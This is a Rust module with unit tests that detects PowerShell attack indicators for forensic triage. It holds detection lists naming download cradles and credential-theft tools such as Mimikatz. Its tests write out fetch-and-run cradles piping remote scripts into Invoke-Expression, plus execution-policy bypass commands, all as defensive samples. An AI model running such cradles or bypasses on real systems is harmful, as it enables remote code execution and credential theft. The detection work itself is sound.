//! Non-destructive forensic triage indicator detection for PowerShell commands.

use serde::Serialize;

/// Lightweight forensic indicators attached to commands without altering the raw text.
#[derive(Debug, Clone, Copy, Default, Serialize, PartialEq, Eq)]
pub struct CommandIndicators {
    pub has_encoded_command: bool,
    pub has_download_cradle: bool,
    pub has_iex: bool,
    pub has_credential_cmdlet: bool,
    pub has_execution_policy_bypass: bool,
}

impl CommandIndicators {
    /// Analyze a PowerShell command string without modifying it.
    pub fn detect(command: &str) -> Self {
        let lower = command.to_ascii_lowercase();
        let tokens = tokenize(&lower);
        Self {
            has_encoded_command: detect_encoded_command(&tokens),
            has_download_cradle: detect_download_cradle(&lower, &tokens),
            has_iex: detect_iex(&tokens),
            has_credential_cmdlet: detect_credential_cmdlet(&lower, &tokens),
            has_execution_policy_bypass: detect_execution_policy_bypass(&tokens),
        }
    }

    /// Combine two indicator sets with logical OR.
    pub fn merge(&mut self, other: Self) {
        self.has_encoded_command |= other.has_encoded_command;
        self.has_download_cradle |= other.has_download_cradle;
        self.has_iex |= other.has_iex;
        self.has_credential_cmdlet |= other.has_credential_cmdlet;
        self.has_execution_policy_bypass |= other.has_execution_policy_bypass;
    }

    /// Returns true if any indicator triggered.
    pub fn any(self) -> bool {
        self.has_encoded_command
            || self.has_download_cradle
            || self.has_iex
            || self.has_credential_cmdlet
            || self.has_execution_policy_bypass
    }
}

/// Split a lowercased PowerShell command into argument/identifier tokens.
/// Keeps `-` and `/` prefixes and `-` inside cmdlet names (e.g. `invoke-webrequest`).
fn tokenize(lower: &str) -> Vec<&str> {
    lower
        .split(|c: char| {
            c.is_whitespace()
                || matches!(
                    c,
                    '|' | ';' | '(' | ')' | '{' | '}' | '[' | ']' | ',' | '"' | '\'' | '`'
                )
        })
        .filter(|t| !t.is_empty())
        .collect()
}

fn strip_param_prefix(token: &str) -> Option<&str> {
    let rest = token.strip_prefix('-').or_else(|| token.strip_prefix('/'))?;
    // Allow PowerShell colon/equals parameter syntax like `-EncodedCommand:...`
    let name = rest.split([':', '=']).next().unwrap_or(rest);
    (!name.is_empty()).then_some(name)
}

fn strip_param_value(token: &str) -> Option<&str> {
    let rest = token.strip_prefix('-').or_else(|| token.strip_prefix('/'))?;
    rest.split_once([':', '='])
        .map(|(_, v)| v.trim_matches(['"', '\'']))
        .filter(|v| !v.is_empty())
}

fn is_powershell_invocation(tokens: &[&str]) -> bool {
    tokens.iter().any(|t| {
        let base = t.rsplit(['\\', '/']).next().unwrap_or(t);
        matches!(
            base,
            "powershell" | "powershell.exe" | "pwsh" | "pwsh.exe" | "powershell_ise.exe"
        )
    })
}

fn detect_encoded_command(tokens: &[&str]) -> bool {
    let has_ps_host = is_powershell_invocation(tokens);
    for token in tokens {
        let Some(name) = strip_param_prefix(token) else {
            continue;
        };
        if name == "ec" {
            return true;
        }
        if name.len() >= 3 && "encodedcommand".starts_with(name) {
            return true;
        }
        if has_ps_host && (name == "e" || name == "en") {
            return true;
        }
    }
    false
}

fn detect_download_cradle(lower: &str, tokens: &[&str]) -> bool {
    const SUBSTRINGS: &[&str] = &[
        "downloadstring",
        "downloaddata",
        "downloadfile",
        "net.webclient",
        "openread(",
        "start-bitstransfer",
    ];
    if SUBSTRINGS.iter().any(|needle| lower.contains(needle)) {
        return true;
    }

    for token in tokens {
        let bare = token.trim_start_matches(['&', '.']);
        if matches!(
            bare,
            "invoke-webrequest" | "invoke-restmethod" | "iwr" | "irm" | "start-bitstransfer"
        ) {
            return true;
        }
    }
    false
}

fn detect_iex(tokens: &[&str]) -> bool {
    tokens.iter().any(|token| {
        let bare = token.trim_start_matches(['&', '.']);
        matches!(bare, "iex" | "invoke-expression")
    })
}

fn detect_credential_cmdlet(lower: &str, tokens: &[&str]) -> bool {
    const SUBSTRINGS: &[&str] = &[
        "system.management.automation.pscredential",
        "credentialmanager",
        "invoke-mimikatz",
    ];
    if SUBSTRINGS.iter().any(|needle| lower.contains(needle)) {
        return true;
    }

    tokens.iter().any(|token| {
        let bare = token.trim_start_matches(['&', '.']);
        matches!(
            bare,
            "get-credential"
                | "convertto-securestring"
                | "convertfrom-securestring"
                | "export-clixml"
                | "import-clixml"
                | "pscredential"
                | "get-storedcredential"
                | "get-secret"
                | "cmdkey"
                | "cmdkey.exe"
                | "vaultcmd"
                | "vaultcmd.exe"
        )
    })
}

fn is_bypass_policy_value(value: &str) -> bool {
    matches!(value, "bypass" | "unrestricted")
}

fn detect_execution_policy_bypass(tokens: &[&str]) -> bool {
    let mut has_set_execution_policy = false;
    let mut has_bypass_word = false;

    for (index, token) in tokens.iter().enumerate() {
        let bare = token.trim_start_matches(['&', '.']);
        if bare == "set-executionpolicy" {
            has_set_execution_policy = true;
        }
        if is_bypass_policy_value(bare) {
            has_bypass_word = true;
        }
        if let Some(name) = strip_param_prefix(token) {
            let is_ep_flag = name == "ep"
                || (name.len() >= 2 && "executionpolicy".starts_with(name));
            if is_ep_flag {
                if let Some(inline_val) = strip_param_value(token) {
                    if is_bypass_policy_value(inline_val) {
                        return true;
                    }
                } else if let Some(next) = tokens.get(index + 1)
                    && is_bypass_policy_value(next)
                {
                    return true;
                }
            }
        }
    }

    has_set_execution_policy && has_bypass_word
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_encoded_command_variants() {
        assert!(CommandIndicators::detect("powershell.exe -enc SQBFAFgA").has_encoded_command);
        assert!(
            CommandIndicators::detect("pwsh -EncodedCommand SQBFAFgA").has_encoded_command
        );
        assert!(CommandIndicators::detect("powershell -ec SQBFAFgA").has_encoded_command);
        assert!(CommandIndicators::detect("powershell -e SQBFAFgA").has_encoded_command);
        assert!(!CommandIndicators::detect("Get-ChildItem -Exclude *.log").has_encoded_command);
        assert!(!CommandIndicators::detect("grep -e pattern file.txt").has_encoded_command);
    }

    #[test]
    fn detects_download_cradle_and_iex() {
        let ind = CommandIndicators::detect(
            "IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/a.ps1')",
        );
        assert!(ind.has_download_cradle);
        assert!(ind.has_iex);

        let ind2 = CommandIndicators::detect("irm https://example.invalid/s.ps1 | Invoke-Expression");
        assert!(ind2.has_download_cradle);
        assert!(ind2.has_iex);

        let benign = CommandIndicators::detect("Confirm-Item -Path C:\\firm\\prefix.txt");
        assert!(!benign.has_download_cradle);
        assert!(!benign.has_iex);
    }

    #[test]
    fn detects_credentials_and_exec_policy_bypass() {
        let ind = CommandIndicators::detect(
            "$c = Get-Credential; $c | Export-Clixml C:\\temp\\cred.xml",
        );
        assert!(ind.has_credential_cmdlet);
        assert!(!ind.has_execution_policy_bypass);

        let ep1 = CommandIndicators::detect("powershell.exe -NoP -ep Bypass -File run.ps1");
        assert!(ep1.has_execution_policy_bypass);

        let ep2 = CommandIndicators::detect("Set-ExecutionPolicy Unrestricted -Scope Process");
        assert!(ep2.has_execution_policy_bypass);

        let ep3 = CommandIndicators::detect("Get-ExecutionPolicy -List");
        assert!(!ep3.has_execution_policy_bypass);
    }
}
